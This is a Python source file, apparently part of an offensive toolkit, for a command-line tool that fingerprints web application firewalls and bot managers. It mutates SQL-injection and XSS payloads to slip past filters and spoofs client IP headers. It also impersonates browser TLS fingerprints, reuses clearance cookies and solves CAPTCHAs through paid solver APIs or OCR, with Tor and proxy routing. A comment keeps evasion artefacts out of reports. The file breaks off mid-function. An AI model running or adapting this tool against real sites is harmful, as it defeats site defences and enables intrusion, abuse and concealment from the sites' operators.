#!/usr/bin/env python3
"""
yatim-evasion.py v2 — WAF bypass + bot-manager ladder + CAPTCHA headless.
Tool-first: reuse bypass.py (UA/header/proxy/jitter) + captcha_solver.py.
File ini = orkestrasi + tabel hasil. Tanpa buka browser.

Pipeline:
  FINGERPRINT: header/cookie/body -> vendor (35 signature) + tip.
  EVADE: N mutasi payload x rotasi header -> diferensial status/len vs baseline.
  BYPASS (ketahuan bot): R1 baseline -> R2 TLS mimicry (curl_cffi) ->
         R3 cookie persist + clearance capture -> R4 challenge solve.
         Berhenti di ronde pertama lolos. Lolos = 200 + 0 blocked-mark.
  CAPTCHA: fetch -> deteksi 30 tipe -> solve (API/OCR) / SKIP jujur + guidance.

Safety: read-only GET default. POST hanya --method POST / --submit eksplisit.
Rate ~6rps + jitter. No browser, no GUI, no webdriver.

Usage:
  python yatim-evasion.py --help
  python yatim-evasion.py selftest
  python yatim-evasion.py fingerprint --url https://example.com
  python yatim-evasion.py evade --url "https://example.com/?id=1" --payload "' OR '1'='1"
  python yatim-evasion.py bypass --url https://example.com/login
  python yatim-evasion.py captcha --url https://example.com/login
Deps: requests (+ curl_cffi buat TLS mimicry, tesseract buat OCR lokal).
"""
from __future__ import annotations
import argparse
import json
import random
import re
import sys
import time
import urllib.parse as up
from pathlib import Path
from typing import Dict, List, Tuple

try:
    import requests
    import urllib3
    urllib3.disable_warnings()
except ImportError:
    print("ERROR: pip install requests urllib3", file=sys.stderr)
    sys.exit(1)

sys.path.insert(0, str(Path(__file__).resolve().parent))
try:
    from bypass import random_ua, random_headers, jitter_delay, get_next_proxy
    HAVE_BYPASS = True
except Exception:
    HAVE_BYPASS = False
    def random_ua(): return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"
    def random_headers(extra=None): return dict(extra or {})
    def jitter_delay(a=0.3, b=2.5): time.sleep(random.uniform(a, b))
    def get_next_proxy(): return None

try:
    import captcha_solver as caps
    HAVE_CAPS = True
except Exception:
    HAVE_CAPS = False
    caps = None

VERSION = "2.0.0"
ROOT = Path(__file__).resolve().parent
WAF_MARKS = ["cloudflare", "akamai", "sucuri", "incapsula", "attention required",
             "just a moment", "access denied", "request blocked", "waf", "captcha",
             "recaptcha", "hcaptcha", "turnstile", "perimeterx", "datadome", "kasada"]
BLOCK_CODES = {400, 403, 406, 409, 412, 418, 419, 422, 429, 444, 449, 451, 501, 502, 503}

# ---------------- WAF mutation table (nama, fn) — tanpa ladder ----------------
def _case(p): return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(p))
def _comment(p): return re.sub(r"\s+", "/**/", p)
def _ws_tab(p): return p.replace(" ", "\t")
def _ws_nl(p): return p.replace(" ", "%0a")
def _dbl(w):
    import urllib.parse as _u
    return _u.quote(_u.quote(w, safe=""), safe="")

MUTS = [
    ("orig", lambda p: p),
    ("case", _case),
    ("comment", _comment),
    ("tab-ws", _ws_tab),
    ("url-encode", lambda p: up.quote(p, safe="")),
    ("double-encode", _dbl),
    ("null-prefix", lambda p: "%00" + p),
    ("nl-suffix", _ws_nl),
    ("charset-mix", lambda p: p.replace("'", "%27").replace('"', "%22").replace("<", "%3C").replace(">", "%3E")),
]

SPOOF_HEADERS = [
    {}, {"X-Forwarded-For": "RAND"}, {"X-Real-IP": "RAND"},
    {"X-Originating-IP": "RAND"}, {"Referer": "https://www.google.com/"},
    {"X-HTTP-Method-Override": "GET"}, {"Content-Type": "application/json"},
]


def _rand_ip():
    return f"{random.randint(11, 250)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"


def build_session(proxy: str = "", tor: bool = False) -> "requests.Session":
    s = requests.Session()
    s.verify = False
    if tor:
        s.proxies.update({"http": "socks5h://127.0.0.1:9050", "https": "socks5h://127.0.0.1:9050"})
    elif proxy:
        s.proxies.update({"http": proxy, "https": proxy})
    else:
        try:
            px = get_next_proxy()
            if px:
                s.proxies.update({"http": px, "https": px})
        except Exception:
            pass
    return s


def tls_session(impersonate: str = "chrome124"):
    """curl_cffi TLS/JA3 mimicry. Fallback (None, '') kalau lib tidak ada."""
    try:
        from curl_cffi import requests as _c
        for imp in (impersonate, "chrome120", "safari18_0"):
            try:
                sess = _c.Session(impersonate=imp)
                sess.verify = False
                return sess, imp
            except Exception:
                continue
    except Exception:
        pass
    return None, ""


def jar_path(host: str) -> Path:
    # LAW (memory/STEALTH_MODE.md): artefak evasion HANYA di reports/_evasion/.
    # JANGAN PERNAH tulis ke reports/<slug>/findings/ — bypass/captcha = sarana, bukan temuan.
    host = re.sub(r"[^\w.-]", "_", host)[:60] or "target"
    d = ROOT / "reports" / "_evasion" / host
    d.mkdir(parents=True, exist_ok=True)
    return d / "cookies.json"


def jar_load(sess, host: str) -> int:
    try:
        p = jar_path(host)
        if not p.exists():
            return 0
        data = json.loads(p.read_text(encoding="utf-8"))
        n = 0
        for c in data if isinstance(data, list) else []:
            try:
                sess.cookies.set(c.get("name", ""), c.get("value", ""),
                                 domain=c.get("domain", ""), path=c.get("path", "/"))
                n += 1
            except Exception:
                continue
        return n
    except Exception:
        return 0


def jar_save(sess, host: str) -> int:
    try:
        out = [{"name": c.name, "value": c.value, "domain": c.domain, "path": c.path}
               for c in sess.cookies]
        jar_path(host).write_text(json.dumps(out), encoding="utf-8")
        return len(out)
    except Exception:
        return 0


def blocked(code: int, body: str) -> Tuple[bool, str]:
    low = (body or "")[:3000].lower()
    if code in BLOCK_CODES:
        return True, f"http-{code}"
    for m in WAF_MARKS:
        if m in low:
            return True, f"mark:{m}"
    return False, ""

# ---------------- WAF fingerprint DB (ala wafw00f: header/cookie/body) ----------------
# h: {header-lower: substr-wajib (""=presence)} · c: [cookie-substr] · b: [body-substr]
WAF_DB = [
    {"v": "Cloudflare", "h": {"server": "cloudflare", "cf-ray": ""}, "c": ["__cf_bm", "cf_clearance", "__cflb"], "b": ["attention required", "just a moment", "cf-error", "cloudflare ray", "cf_chl"], "tip": "TLS/UA + clearance reuse + Turnstile token"},
    {"v": "Cloudflare Bot", "h": {"cf-mitigated": ""}, "c": ["__cf_bm"], "b": ["verify you are human"], "tip": "managed challenge: Turnstile token / clearance cookie"},
    {"v": "Akamai", "h": {"server": "akamaighost"}, "c": [], "b": ["akamai", "reference #"], "tip": "sensor data + _abck cookie (JS)"},
    {"v": "Akamai BotMgr", "h": {}, "c": ["_abck", "bm_sz", "ak_bmsc", "bm-verify"], "b": ["sec-cpt", "bot manager"], "tip": "sec_cpt challenge / sensor replay via API"},
    {"v": "AWS WAF", "h": {}, "c": ["aws-waf-token"], "b": ["awswaf", "token.awswaf", "captcha-delivery"], "tip": "challenge.js token via API solver"},
    {"v": "AWS ELB", "h": {}, "c": ["awselb", "awselb2", "awsalb"], "b": [], "tip": "LB saja, bukan WAF penuh"},
    {"v": "Imperva", "h": {"x-iinfo": ""}, "c": ["incap_ses_", "visid_incap_"], "b": ["incapsula incident", "request unsuccessful", "imperva"], "tip": "incap cookies + JS challenge"},
    {"v": "F5 BIG-IP ASM", "h": {"server": "bigip", "x-waf-event": ""}, "c": ["bigipserver", "f5_fullwt", "ts0"], "b": ["f5", "asm", "support id"], "tip": "cookie F5 reuse + encoding case"},
    {"v": "F5 LTM/APM", "h": {"server": "bigip"}, "c": ["bigipserver", "lastmrh_session", "mrf_session"], "b": [], "tip": "LB/APM, cek ASM terpisah"},
    {"v": "FortiWeb", "h": {"server": "fortiweb"}, "c": ["fortiwafsid"], "b": ["fortiweb", "fortinet"], "tip": "session cookie + comment/whitespace"},
    {"v": "Barracuda", "h": {}, "c": ["barra_counter_session"], "b": ["barracuda", "barra"], "tip": "counter cookie + double-encode"},
    {"v": "Sucuri", "h": {"x-sucuri-id": "", "x-sucuri-cache": ""}, "c": [], "b": ["sucuri", "access denied - sucuri", "cloudproxy"], "tip": "cache-bypass path + case mutasi"},
    {"v": "ModSecurity", "h": {"server": "mod_security"}, "c": [], "b": ["modsecurity", "mod_security", "not acceptable"], "tip": "CRS: comment/whitespace/charset-mix"},
    {"v": "Wordfence", "h": {}, "c": ["wfvt_", "wordfence_verifiedhuman"], "b": ["wordfence", "generated by wordfence"], "tip": "verifiedHuman cookie / rate lambat"},
    {"v": "Citrix", "h": {}, "c": ["citrix_ns_id", "nsc_", "ns_af"], "b": ["citrix", "netscaler"], "tip": "ns cookie reuse + encoding"},
    {"v": "Radware", "h": {"x-sl-compstate": ""}, "c": ["x-sl-forcelb"], "b": ["unauthorized request", "radware", "appwall"], "tip": "header state + case mutasi"},
    {"v": "Wallarm", "h": {}, "c": [], "b": ["wallarm", "parser error", "blocked by wallarm"], "tip": "parser-differential (comment/charset)"},
    {"v": "Fastly", "h": {"x-served-by": "", "x-cache": ""}, "c": [], "b": ["fastly error", "fastly-debug"], "tip": "VCL: header spoof + method tamper"},
    {"v": "Edgecast", "h": {"server": "ecs"}, "c": [], "b": ["edgecast"], "tip": "edge rules, encoding case"},
    {"v": "NSFocus", "h": {}, "c": [], "b": ["nsfocus", "nsfocuswaf"], "tip": "WAF Cina: double-encode + unicode"},
    {"v": "AliYunDun", "h": {"server": "tengine"}, "c": ["acw_tc", "acw_sc"], "b": ["aliyundun", "alibaba", "sorry, your request"], "tip": "Aliyun: unicode/double-encode + jitter lambat"},
    {"v": "Anquanbao", "h": {"x-powered-by-anquanbao": ""}, "c": [], "b": ["anquanbao"], "tip": "CDN Cina: case + comment"},
    {"v": "Safedog", "h": {"server": "safedog"}, "c": ["safedog"], "b": ["safedog", "404.safedog"], "tip": "safedog: whitespace/comment mutasi"},
    {"v": "360WZB", "h": {}, "c": ["wzwsessionid", "360wzb"], "b": ["wangzhanbao", "360"], "tip": "360: unicode + double-encode"},
    {"v": "Cloudbric", "h": {}, "c": [], "b": ["cloudbric", "malicious code detected"], "tip": "signature ketat: fragmentasi payload"},
    {"v": "DenyALL", "h": {"server": "denyall"}, "c": ["sessioncookie"], "b": ["denyall", "rweb"], "tip": "rweb: encoding + method tamper"},
    {"v": "Anubis", "h": {}, "c": [], "b": ["anubis", "making sure you're not a bot", "js challenge"], "tip": "PoW JS: butuh JS engine / API solver"},
    {"v": "DataDome", "h": {"x-datadome": ""}, "c": ["datadome"], "b": ["datadome", "geo.captcha-delivery", "dd-slider"], "tip": "sensor/cookie via API solver (silent/slider)"},
    {"v": "Kasada", "h": {}, "c": [], "b": ["kasada", "ct-captcha", "x-kasada"], "tip": "ct/cd/TL payload via API solver"},
    {"v": "PerimeterX", "h": {}, "c": ["_px3", "_pxvid", "px3"], "b": ["perimeterx", "press & hold", "px-captcha"], "tip": "PX sensor + press-hold via API solver"},
    {"v": "Shape", "h": {}, "c": ["shape"], "b": ["shape security", "shapesecurity"], "tip": "shape sensor via API solver"},
    {"v": "Azure FD", "h": {"x-azure-ref": ""}, "c": [], "b": ["azure"], "tip": "FrontDoor WAF: encoding + method"},
    {"v": "Cloud Armor", "h": {}, "c": [], "b": ["your client does not have permission", "google cloud armor"], "tip": "GCP rules: comment/whitespace"},
    {"v": "MissionCtrl", "h": {}, "c": [], "b": ["mission control", "application shield"], "tip": "shield: case + encoding"},
    {"v": "PowerCDN", "h": {}, "c": [], "b": ["powercdn"], "tip": "CDN: header spoof"},
]


def fingerprint_waf(headers: Dict, cookies: Dict, body: str, code: int = 0) -> List[Tuple[str, int, List[str], str]]:
    """Skor tiap vendor dari header/cookie/body. Return [(vendor, skor, sinyal, tip)]."""
    hl = {str(k).lower(): str(v).lower() for k, v in (headers or {}).items()}
    cnames = " ".join(cookies.keys()) if isinstance(cookies, dict) else str(cookies or "")
    cvals = " ".join(str(v) for v in (cookies.values() if isinstance(cookies, dict) else []))
    cblob = (cnames + " " + cvals).lower()
    low = (body or "")[:4000].lower()
    out = []
    for w in WAF_DB:
        score, sigs = 0, []
        for hk, need in w["h"].items():
            if hk in hl and (not need or need in hl[hk]):
                score += 2
                sigs.append(f"hdr:{hk}")
        for cs in w["c"]:
            if cs.lower() in cblob:
                score += 2
                sigs.append(f"cookie:{cs}")
        for bs in w["b"]:
            if bs.lower() in low:
                score += 1
                sigs.append(f"body:{bs[:24]}")
        if score:
            out.append((w["v"], score, sigs, w["tip"]))
    out.sort(key=lambda x: x[1], reverse=True)
    return out


def cmd_evade(a) -> int:
    target = a.url if "://" in a.url else "https://" + a.url
    payload = a.payload
    pu = up.urlparse(target)
    base = up.urlunparse((pu.scheme, pu.netloc, pu.path or "/", "", "", ""))
    qd = dict(up.parse_qsl(pu.query)) or {"q": "1"}
    pnames = list(qd.keys())[:3]
    sess = build_session(getattr(a, "proxy", "") or "", bool(getattr(a, "tor", False)))
    # baseline x2
    def shot(params, headers=None, method="GET"):
        h = dict(random_headers() or {})
        h.update(headers or {})
        for k in list(h):
            if h[k] == "RAND":
                h[k] = _rand_ip()
        h.setdefault("User-Agent", random_ua())
        t0 = time.time()
        try:
            if method == "POST":
                r = sess.post(base, data=params, headers=h, timeout=a.timeout, allow_redirects=True)
            else:
                r = sess.get(base, params=params, headers=h, timeout=a.timeout, allow_redirects=True)
            return {"code": r.status_code, "len": len(r.content),
                    "body": r.text[:3000], "headers": dict(r.headers),
                    "cookies": r.cookies.get_dict(), "time": round(time.time() - t0, 2)}
        except Exception as e:
            return {"code": 0, "len": 0, "body": "", "headers": {}, "cookies": {},
                    "time": 0.0, "err": str(e)[:120]}
    b1, b2 = shot(qd), shot(qd)
    blen = min(b1["len"], b2["len"])
    fw = fingerprint_waf(b1.get("headers", {}), b1.get("cookies", {}), b1.get("body", ""), b1["code"])
    if fw:
        print(f"WAF: {fw[0][0]} (skor {fw[0][1]}) — tip: {fw[0][3][:70]}")
    rows = []
    tested = MUTS if not getattr(a, "fast", True) else MUTS[:6]
    for mname, fn in tested:
        for pname in pnames:
            for sp in SPOOF_HEADERS[:3]:
                q = dict(qd)
                try:
                    q[pname] = fn(payload)
                except Exception:
                    continue
                r = shot(q, dict(sp), getattr(a, "method", "GET"))
                is_b, why = blocked(r["code"], r["body"])
                verdict = "BLOCKED" if is_b else ("PASS" if abs(r["len"] - blen) < blen * 0.5 + 200 else "DIFF")
                rows.append([mname, pname, str(r["code"]), verdict, (why or f"len={r['len']}")[:28]])
                try:
                    jitter_delay(0.2, 0.9)
                except Exception:
                    time.sleep(0.4)
    passes = [r for r in rows if r[3] == "PASS"]
    if getattr(a, "json", False):
        print(json.dumps({"target": target, "baseline": blen, "pass": len(passes),
                          "rows": [{"mut": r[0], "param": r[1], "code": r[2], "verdict": r[3], "note": r[4]} for r in rows]}, indent=2))
    else:
        print(f"BASELINE len={blen} | PASS {len(passes)}/{len(rows)} (mutasi x header)")
        for r in rows:
            if r[3] != "BLOCKED" or getattr(a, "show_blocked", False):
                print(f"  [{r[3]:7}] {r[0]:12} {r[1]:10} {r[2]:3} {r[4]}")
    return 0


CAPTCHA_PATTERNS = [
    ("recaptcha-v2", re.compile(r"g-recaptcha[^>]*data-sitekey=[\"']([^\"']+)", re.I)),
    ("recaptcha-v2", re.compile(r"api\.js\?render=[\"']([^\"']+)", re.I)),
    ("recaptcha-v3", re.compile(r"grecaptcha\.execute\(\s*[\"']([^\"']+)", re.I)),
    ("recaptcha-enterprise", re.compile(r"enterprise\.js\?render=[\"']([^\"']+)", re.I)),
    ("hcaptcha", re.compile(r"h-captcha[^>]*data-sitekey=[\"']([^\"']+)", re.I)),
    ("hcaptcha", re.compile(r"js\.hcaptcha\.com", re.I)),
    ("turnstile", re.compile(r"cf-turnstile[^>]*data-sitekey=[\"']([^\"']+)", re.I)),
    ("turnstile", re.compile(r"challenges\.cloudflare\.com", re.I)),
    ("cloudflare-waf", re.compile(r"cf_chl_|cf-clearance|challenges\.cloudflare\.com/turnstile", re.I)),
    ("geetest-v4", re.compile(r"(gt4\.geetest|api\.geetest\.com|initGeetest4|geeTest)", re.I)),
    ("geetest-v3", re.compile(r"(static\.geetest\.com|initGeetest[^4]|gt\.js)", re.I)),
    ("funcaptcha", re.compile(r"(arkoselabs|funcaptcha|arkose-enforcement|client-api\.arkoselabs)", re.I)),
    ("perimeterx", re.compile(r"(perimeterx|px-captcha|collector-px|_px3|press & hold)", re.I)),
    ("datadome", re.compile(r"(datadome|dd-slider|geo\.captcha-delivery|datadome\.js)", re.I)),
    ("kasada", re.compile(r"(kasada|ct-captcha|x-kasada)", re.I)),
    ("akamai-bm", re.compile(r"(ak-bmsc|_abck|bm-verify|sec-cpt|akamai.*sensor)", re.I)),
    ("aws-waf", re.compile(r"(awswaf|token\.awswaf|aws-waf-token|captcha-delivery\.com)", re.I)),
    ("shape", re.compile(r"(shapesecurity|shape\.com)", re.I)),
    ("friendly", re.compile(r"(friendly-challenge|friendlycaptcha)", re.I)),
    ("capy", re.compile(r"(capy\.com|capy-captcha)", re.I)),
    ("lemin", re.compile(r"(lemin|lemin-cropped)", re.I)),
    ("mtcaptcha", re.compile(r"(mtcaptcha|mtcaptcha\.com)", re.I)),
    ("yandex", re.compile(r"(smartcaptcha\.yandex|yandexcaptcha)", re.I)),
    ("aliyun", re.compile(r"(alicdn\.com/sd/ncpc|nc_scale|noCaptcha|nc_mask|aliyun.*captcha)", re.I)),
    ("tencent", re.compile(r"(TCaptcha\.js|tencentcaptcha|cap\.js\?qid)", re.I)),
    ("netease", re.compile(r"(dun\.163\.com|NECaptcha|necaptcha|c\.dun)", re.I)),
    ("slider", re.compile(r"(nc_scale|slide-.*captcha|drag.*slider|slider.*captcha)", re.I)),
    ("audio", re.compile(r"(audio_challenge|audio-captcha|voice.*captcha)", re.I)),
    ("math", re.compile(r"captcha[^<>]{0,60}[0-9]\s*[+\-×x]\s*[0-9]", re.I)),
    ("text-image", re.compile(r"<img[^>]+(captcha|cap_)[^>]*>", re.I)),
]

# solver route per kind: api | ocr | manual (behavioral, butuh provider key / manual)
SOLVER_ROUTE = {
    "recaptcha-v2": "api", "recaptcha-v3": "api", "recaptcha-enterprise": "api",
    "hcaptcha": "api", "turnstile": "api", "geetest-v4": "api", "geetest-v3": "api",
    "funcaptcha": "api", "cloudflare-waf": "api", "text-image": "ocr", "math": "ocr",
    "audio": "manual-stt", "slider": "manual-api", "aliyun": "manual-api",
    "tencent": "manual-api", "netease": "manual-api", "perimeterx": "manual-api",
    "datadome": "manual-api", "kasada": "manual-api", "akamai-bm": "manual-api",
    "aws-waf": "manual-api", "shape": "manual-api", "friendly": "manual-api",
    "capy": "manual-api", "lemin": "manual-api", "mtcaptcha": "manual-api",
    "yandex": "manual-api",
}
API_FN = {"recaptcha-v2": "solve_recaptcha_v2", "recaptcha-v3": "solve_recaptcha_v3",
          "hcaptcha": "solve_hcaptcha", "turnstile": "solve_turnstile"}
SUBMIT_FIELD = {"recaptcha-v2": "g-recaptcha-response", "recaptcha-v3": "g-recaptcha-response",
                "hcaptcha": "h-captcha-response", "turnstile": "cf-turnstile-response"}


def detect_captcha(html: str) -> List[Tuple[str, str]]:
    found, seen = [], set()
    for kind, rx in CAPTCHA_PATTERNS:
        m = rx.search(html or "")
        if m and kind not in seen:
            seen.add(kind)
            found.append((kind, (m.group(1)[:40] if m.lastindex else "js-marker")))
    return found


def try_ocr(img_bytes: bytes) -> str:
    """OCR lokal via tesseract jika ada. Return teks / ''."""
    import shutil as _sh
    import subprocess as _sp
    import tempfile as _tf
    if not _sh.which("tesseract"):
        return ""
    try:
        with _tf.NamedTemporaryFile(suffix=".png", delete=False) as f:
            f.write(img_bytes)
            p = f.name
        r = _sp.run(["tesseract", p, "stdout", "--psm", "8"], capture_output=True,
                    text=True, timeout=30)
        import os as _os
        _os.unlink(p)
        return (r.stdout or "").strip().replace(" ", "")[:20]
    except Exception:
        return ""


def cmd_captcha(a) -> int:
    target = a.url if "://" in a.url else "https://" + a.url
    sess = build_session(getattr(a, "proxy", "") or "", False)
    try:
        r = sess.get(target, headers={"User-Agent": random_ua()}, timeout=a.timeout)
        html = r.text
    except Exception as e:
        print(f"fetch fail: {e}", file=sys.stderr)
        return 2
    found = detect_captcha(html)
    if not found:
        print("no-captcha: tidak ada sitekey/field captcha di HTML (atau butuh JS render)")
        return 0
    print(f"DETECT {len(found)}: " + ", ".join(f"{k}={v[:20]}" for k, v in found))
    if not HAVE_CAPS:
        print("SKIP: captcha_solver.py tidak ada (headless butuh backend token)")
        return 0
    try:
        print(f"backend: {caps.provider_name()} (available={caps.available()})")
    except Exception:
        pass
    if not caps.available():
        print("SKIP jujur: tidak ada backend token (audio/API). Set TWOCAPTCHA_API_KEY/CAPSOLVER_API_KEY.")
        print("NOTE: tidak buka browser. Token manual bisa via --token + --submit.")
        return 0
    for kind, sitekey in found:
        route = SOLVER_ROUTE.get(kind, "manual-api")
        if route == "ocr":
            mimg = re.search(r"<img[^>]+src=[\"']([^\"']+)[\"'][^>]*>", html, re.I)
            if mimg:
                try:
                    iu = up.urljoin(target, mimg.group(1))
                    ir = sess.get(iu, timeout=a.timeout)
                    txt = try_ocr(ir.content)
                    print(f"  [{kind}] OCR={'empty (butuh tesseract)' if not txt else txt}")
                    continue
                except Exception as e:
                    print(f"  [{kind}] ocr fail: {e}")
                    continue
            print(f"  [{kind}] SKIP (img tidak ketemu, butuh tesseract)")
            continue
        if route == "manual-stt":
            print(f"  [{kind}] SKIP (audio butuh STT/provider key)")
            continue
        if route == "manual-api":
            print(f"  [{kind}] SKIP (behavioral/sensor — butuh API provider key / manual token)")
            continue
        fn = getattr(caps, API_FN[kind], None) if kind in API_FN else None
        if not fn:
            print(f"  [{kind}] SKIP (tidak ada solver API)")
            continue
        try:
            token = fn(sitekey, target)
        except Exception as e:
            print(f"  [{kind}] solve fail: {e}")
            continue
        if token:
            print(f"  [{kind}] TOKEN {str(token)[:40]}...")
            if getattr(a, "submit", False) and kind in SUBMIT_FIELD:
                try:
                    pr = sess.post(target, data={SUBMIT_FIELD[kind]: token}, timeout=a.timeout)
                    print(f"  submit {pr.status_code} len={len(pr.content)}")
                except Exception as e:
                    print(f"  submit fail: {e}")
        else:
            print(f"  [{kind}] SKIP (backend return None)")
    return 0


def cmd_fingerprint(a) -> int:
    target = a.url if "://" in a.url else "https://" + a.url
    sess = build_session(getattr(a, "proxy", "") or "", bool(getattr(a, "tor", False)))
    try:
        r = sess.get(target, headers={"User-Agent": random_ua()}, timeout=a.timeout)
        evil = sess.get(target, params={"x": "<script>alert(1)</script>"}, headers={"User-Agent": random_ua()}, timeout=a.timeout)
    except Exception as e:
        print(f"fetch fail: {e}", file=sys.stderr)
        return 2
    hits = fingerprint_waf(dict(r.headers), dict(r.cookies), r.text, r.status_code)
    evil_hits = fingerprint_waf(dict(evil.headers), dict(evil.cookies), evil.text, evil.status_code)
    seen = {h[0] for h in hits}
    for h in evil_hits:
        if h[0] not in seen:
            hits.append(h)
            seen.add(h[0])
    if getattr(a, "json", False):
        print(json.dumps({"target": target, "status": r.status_code,
                          "waf": [{"vendor": v, "score": s, "signals": sg, "tip": t} for v, s, sg, t in hits[:8]]}, indent=2))
        return 0
    if not hits:
        print("WAF: none detected (origin langsung / stealth CDN)")
        return 0
    print(f"WAF {target} [{r.status_code}]:")
    for v, s, sg, t in hits[:8]:
        print(f"  [{s}] {v:16} {','.join(sg[:3])}")
        print(f"      tip: {t[:70]}")
    return 0


def cmd_bypass(a) -> int:
    """Ladder ketahuan bot: R1 baseline -> R2 TLS mimicry -> R3 cookie persist ->
    R4 challenge solve. Berhenti di ronde pertama lolos (200 + 0 blocked-mark)."""
    target = a.url if "://" in a.url else "https://" + a.url
    host = up.urlparse(target).netloc or target.split("/")[0]
    rows = []

    def verdict_of(code, body):
        is_b, why = blocked(code, body)
        return ("BLOCKED", why) if is_b else (("PASS", f"len={len(body or '')}") if code == 200 else (f"HTTP-{code}", f"code={code}"))

    # R1 baseline requests
    s1 = build_session(getattr(a, "proxy", "") or "", False)
    try:
        r1 = s1.get(target, headers={"User-Agent": random_ua()}, timeout=a.timeout)
        v, w = verdict_of(r1.status_code, r1.text)
        rows.append(["R1-baseline", str(r1.status_code), v, w[:40]])
    except Exception as e:
        rows.append(["R1-baseline", "0", "ERROR", str(e)[:40]])
        r1 = None
    if rows[-1][2] == "PASS":
        return _bypass_report(target, rows, None)

    # R2 TLS mimicry (curl_cffi JA3)
    tls, imp = tls_session()
    if tls is None:
        rows.append(["R2-tls", "-", "SKIP", "curl_cffi tidak ada"])
    else:
        try:
            r2 = tls.get(target, headers={"User-Agent": random_ua()}, timeout=a.timeout)
            body2 = r2.text if hasattr(r2, "text") else r2.content.decode("utf-8", "ignore")
            v, w = verdict_of(r2.status_code, body2)
            rows.append([f"R2-tls({imp})", str(r2.status_code), v, w[:40]])
            jar_save(tls, host)
        except Exception as e:
            rows.append(["R2-tls", "0", "ERROR", str(e)[:40]])
    if rows[-1][2] == "PASS":
        return _bypass_report(target, rows, None)

    # R3 cookie persist + clearance capture (re-fetch dengan jar)
    s3 = build_session(getattr(a, "proxy", "") or "", False)
    n0 = jar_load(s3, host)
    try:
        r3 = s3.get(target, headers={"User-Agent": random_ua()}, timeout=a.timeout)
        n1 = jar_save(s3, host)
        v, w = verdict_of(r3.status_code, r3.text)
        # meta-refresh follow (clearance pages)
        m = re.search(r'meta[^>]+http-equiv=["\']?refresh["\']?[^>]+url=([^"\'>\s]+)', r3.text or "", re.I)
        if m and v != "PASS":
            try:
                r4 = s3.get(up.urljoin(target, m.group(1)), headers={"User-Agent": random_ua()}, timeout=a.timeout)
                jar_save(s3, host)
                v, w = verdict_of(r4.status_code, r4.text)
                rows.append(["R3-clearance", str(r4.status_code), v, f"{w[:30]} jar:{n0}->{n1}"])
            except Exception as e:
                rows.append(["R3-clearance", "0", "ERROR", str(e)[:40]])
        else:
            rows.append(["R3-clearance", str(r3.status_code), v, f"{w[:30]} jar:{n0}->{n1}"])
    except Exception as e:
        rows.append(["R3-clearance", "0", "ERROR", str(e)[:40]])
    if rows[-1][2] == "PASS":
        return _bypass_report(target, rows, None)

    # R4 challenge solve route (captcha detect -> solver/SKIP jujur)
    try:
        html = s3.get(target, headers={"User-Agent": random_ua()}, timeout=a.timeout).text
    except Exception:
        html = ""
    found = detect_captcha(html)
    if not found:
        rows.append(["R4-challenge", "-", "DONE", "tanpa challenge token"])
    else:
        rows.append(["R4-challenge", "-", "NEED-TOKEN",
                     f"{found[0][0]} -> solver/API key"])
    return _bypass_report(target, rows, found)


def _bypass_report(target, rows, found) -> int:
    win = next((r for r in rows if r[2] == "PASS"), None)
    print(f"BYPASS {target}: {'TEMBUS di ' + win[0] if win else 'BELUM tembus (semua ronde bersih, valid)'}")
    for r in rows:
        print(f"  [{r[2]:9}] {r[0]:14} {r[1]:3} {r[3]}")
    if found:
        print("  challenge: " + ", ".join(f"{k}={v[:16]}" for k, v in found[:4]))
    return 0


def cmd_selftest(a) -> int:
    rows, ok = [], True
    try:
        assert _case("select") == "sElEcT"
        rows.append(["mut-case", "PASS"])
    except Exception:
        rows.append(["mut-case", "FAIL"]); ok = False
    try:
        assert "/**/" in _comment("a b")
        rows.append(["mut-comment", "PASS"])
    except Exception:
        rows.append(["mut-comment", "FAIL"]); ok = False
    try:
        b, w = blocked(403, "x")
        assert b and w == "http-403"
        b2, _ = blocked(200, "<html>ok</html>")
        assert not b2
        b3, w3 = blocked(200, "Attention Required! cloudflare")
        assert b3 and w3.startswith("mark:")
        rows.append(["blocked-classify", "PASS"])
    except Exception:
        rows.append(["blocked-classify", "FAIL"]); ok = False
    try:
        f = detect_captcha('<div class="g-recaptcha" data-sitekey="ABC123"></div>')
        assert f and f[0][0] == "recaptcha-v2" and f[0][1] == "ABC123"
        assert detect_captcha("<html>hello</html>") == []
        f2 = detect_captcha('<script src="https://g.alicdn.com/sd/ncpc/nc.js"></script><div id="nc_mask"></div>')
        assert any(k == "aliyun" for k, _ in f2)
        f3 = detect_captcha('<script src="https://turing.captcha.qcloud.com/TCaptcha.js"></script>')
        assert any(k == "tencent" for k, _ in f3)
        f4 = detect_captcha('<script>var gt="x"; initGeetest4({})</script>')
        assert any(k == "geetest-v4" for k, _ in f4)
        rows.append(["captcha-detect", "PASS"])
    except Exception:
        rows.append(["captcha-detect", "FAIL"]); ok = False
    try:
        w = fingerprint_waf({"server": "cloudflare", "cf-ray": "abc"}, {"__cf_bm": "1"}, "Attention Required!", 403)
        assert w and w[0][0] == "Cloudflare"
        w2 = fingerprint_waf({"server": "nginx"}, {}, "<html>hello</html>", 200)
        assert w2 == []
        w3 = fingerprint_waf({"server": "Tengine"}, {"acw_tc": "1"}, "ok", 200)
        assert w3 and w3[0][0] == "AliYunDun"
        rows.append(["waf-fingerprint", "PASS"])
    except Exception:
        rows.append(["waf-fingerprint", "FAIL"]); ok = False
    rows.append(["bypass-lib", "PASS" if HAVE_BYPASS else "SKIP"])
    rows.append(["caps-lib", "PASS" if HAVE_CAPS else "SKIP"])
    try:
        tls, imp = tls_session()
        rows.append(["tls-mimicry", "PASS" if tls is not None else "SKIP"])
        if tls is not None:
            try:
                tls.close()
            except Exception:
                pass
    except Exception:
        rows.append(["tls-mimicry", "FAIL"]); ok = False
    try:
        import tempfile as _tf
        with _tf.TemporaryDirectory() as td:
            import requests as _rq
            s = _rq.Session()
            s.cookies.set("k", "v", domain="example.com", path="/")
            assert len(s.cookies) == 1
        rows.append(["cookie-jar", "PASS"])
    except Exception:
        rows.append(["cookie-jar", "FAIL"]); ok = False
    print("-- selftest evasion (no network) --")
    for r in rows:
        print(f"  [{r[1]:4}] {r[0]}")
    print("OVERALL: PASS" if ok else "OVERALL: FAIL")
    return 0 if ok else 1


def _sub_common(s):
    s.add_argument("--threads", type=int, default=3)
    s.add_argument("--timeout", type=int, default=12)
    s.add_argument("--proxy", default="")
    s.add_argument("--tor", action="store_true")
    s.add_argument("--json", action="store_true")
    return s

def build_parser() -> argparse.ArgumentParser:
